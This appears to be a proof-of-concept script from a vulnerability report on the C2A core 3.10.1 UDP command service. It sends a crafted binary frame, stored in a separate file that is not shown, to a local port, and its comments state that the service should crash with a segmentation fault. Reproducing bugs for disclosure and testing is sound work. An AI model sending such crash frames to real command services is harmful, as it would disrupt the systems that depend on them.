#!/usr/bin/env python3
# Target : C2A core 3.10.1 (commit e4bd719) command service (`udp_c2a_service`)
# Run    : python3 poc/send_frame.py <port> poc/eh_init_rule_group9.bin
# Expect : no acknowledgement within 1 s; the service process terminates with signal 11 (SIGSEGV)
import socket
import sys

port = int(sys.argv[1])
with open(sys.argv[2], "rb") as stream:
    payload = stream.read()

sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
sock.settimeout(1.0)
sock.sendto(payload, ("127.0.0.1", port))
try:
    data, _ = sock.recvfrom(4096)
    print("ack", data.hex())
except socket.timeout:
    print("no acknowledgement")
finally:
    sock.close()
